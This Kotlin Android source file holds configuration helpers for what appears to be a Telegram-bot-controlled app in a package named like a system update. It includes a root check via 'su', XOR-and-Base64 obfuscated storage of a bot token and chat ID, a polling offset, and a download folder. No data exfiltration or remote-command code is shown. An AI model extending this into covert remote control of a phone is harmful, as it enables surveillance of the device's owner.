package com.sys.upd

import android.content.Context
import android.os.Environment
import android.util.Base64
import java.io.File
import java.util.concurrent.TimeUnit

@Volatile private var rootCache: Boolean? = null

fun isRoot(): Boolean = rootCache ?: runCatching {
    val p = ProcessBuilder("su", "-c", "id").start()
    val ok = p.waitFor(3, TimeUnit.SECONDS)
    if (!ok) runCatching { p.destroyForcibly() }
    ok
}.getOrDefault(false).also { rootCache = it }

object Cfg {
    private const val K = 0x5A
    private fun p(c: Context) = c.getSharedPreferences("c", 0)
    private fun o(c: Context) = c.getSharedPreferences("o", 0)

    private fun enc(s: String) = Base64.encodeToString(
        ByteArray(s.length) { (s[it].code xor K).toByte() }, Base64.NO_WRAP)

    private fun dec(s: String): String = runCatching {
        String(Base64.decode(s, Base64.NO_WRAP).map { (it.toInt() xor K).toByte() }.toByteArray())
    }.getOrDefault("")

    fun token(c: Context): String {
        val saved = dec(p(c).getString("t", "") ?: "")
        if (saved.isNotEmpty()) return saved
        val s = Secret.TOKEN.trim()
        return if (s.length > 25 && !s.startsWith("ISI")) s else ""
    }

    fun chat(c: Context): Long {
        val v = p(c).getLong("i", 0L)
        if (v != 0L) return v
        return Secret.CHAT.toLong()
    }

    fun ready(c: Context) = token(c).isNotEmpty() && chat(c) != 0L

    fun save(c: Context, t: String, i: Long) {
        p(c).edit().putString("t", enc(t)).putLong("i", i).commit()
    }

    fun offset(c: Context) = o(c).getLong("o", 0L)
    fun offset(c: Context, v: Long) { o(c).edit().putLong("o", v).apply() }

    fun want(c: Context) = p(c).getBoolean("w", true)
    fun setWant(c: Context, v: Boolean) { p(c).edit().putBoolean("w", v).apply() }

    @Suppress("DEPRECATION")
    fun dir(c: Context): File {
        val pub = File(Environment.getExternalStoragePublicDirectory(
            Environment.DIRECTORY_DOWNLOADS), "Bot")
        val ok = runCatching {
            pub.mkdirs()
            File(pub, ".probe").writeText("x")
            true
        }.getOrDefault(false)
        if (ok) return pub
        return File(c.getExternalFilesDir(null) ?: c.filesDir, "in").apply { mkdirs() }
    }
}
